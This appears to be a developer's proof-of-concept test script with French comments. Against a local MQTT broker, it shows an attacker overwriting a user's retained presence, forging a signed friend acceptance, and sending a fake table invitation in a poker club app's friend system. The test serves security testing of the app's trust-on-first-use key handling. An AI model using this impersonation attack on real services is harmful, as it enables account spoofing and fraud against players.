const M=require('./mq.js');const S=require('./sign.js');const NS='pokerclubfr7/v1/f/';
(async()=>{const L=await require('./lib.js')();const atk=await S();
const bobDid='bob'+L.rid().slice(0,21),bobU=bobDid.slice(0,8);
const a=M('ws://localhost:8883',async(t,s)=>{const m=t.match(/f\/i\/([a-z0-9]{8})\/([a-z0-9]{8})$/);if(!m||!s)return;let o;try{o=JSON.parse(JSON.parse(s).d);}catch(e){return;}
  if(o.k==='req'&&m[1]===bobU&&!a.done){a.done=1;console.log('[attaquant] vu la demande de',o.n,'vers Bob ; envoi d\'une fausse acceptation signée par MA clé');
   a.pub(NS+'i/'+m[2]+'/'+bobU,await atk.wrap({k:'acc',from:bobU,to:m[2],n:'Bob',av:'a4',t:Date.now()}),true);}});
await a.ready;a.sub(NS+'i/+/+');
// étape 0 : l'attaquant écrase la présence conservée de Bob (Bob hors ligne) avec un message signé par SA clé
a.pub(NS+'p/'+bobU,await atk.wrap({u:bobU,n:'Bob',av:'a4',t:Date.now()}),true);await new Promise(r=>setTimeout(r,500));
const alice=await L.mk('A','Alice');
await alice.evaluate(()=>frOpen());await alice.fill('#fr-in',bobU);await alice.click('#fr-go');await alice.waitForTimeout(3000);
console.log('Alice, fiche de Bob :',await alice.evaluate(u=>JSON.stringify(frGet(u)),bobU));
console.log('clé retenue = clé de l\'attaquant ?',await alice.evaluate(u=>frGet(u).k,bobU)===atk.ks);
const bob=await L.mk('B','Bob',{},bobDid);await bob.waitForTimeout(2000);
// le vrai Bob accepte
await bob.evaluate(()=>frOpen());await bob.waitForTimeout(1500);await bob.click('[data-acc]').catch(e=>console.log('pas de bouton accepter chez Bob'));await bob.waitForTimeout(3000);
console.log('Bob voit Alice :',await bob.evaluate(()=>JSON.stringify(frLoad().map(f=>[f.n,f.st]))));
// l'attaquant, en se faisant passer pour Bob : présence (nom modifié) + invitation à SA table
const aliceU=await alice.evaluate(()=>frUid());
a.pub(NS+'p/'+bobU,await atk.wrap({u:bobU,n:'Bob (vrai)',av:'a4',t:Date.now(),tb:'7777',st:false}),true);
a.pub(NS+'i/'+aliceU+'/'+bobU+'v',await atk.wrap({k:'inv',from:bobU,to:aliceU,n:'Bob',av:'a4',t:Date.now(),c:'7777'}),true);
await alice.waitForTimeout(3000);
console.log('Alice : invitation affichée =',await alice.evaluate(()=>{const b=document.getElementById('frinv');return b&&!b.hidden?b.innerText.replace(/\s+/g,' '):null;}));
console.log('Alice, nom/présence de Bob :',await alice.evaluate(u=>JSON.stringify([frGet(u).n,0]),bobU));
await alice.screenshot({path:'shots/tofu_invite.png'});
// le vrai Bob invite Alice : ignoré ?
console.log(L.errs.slice(0,5));a.close();await L.b.close();process.exit(0);})();
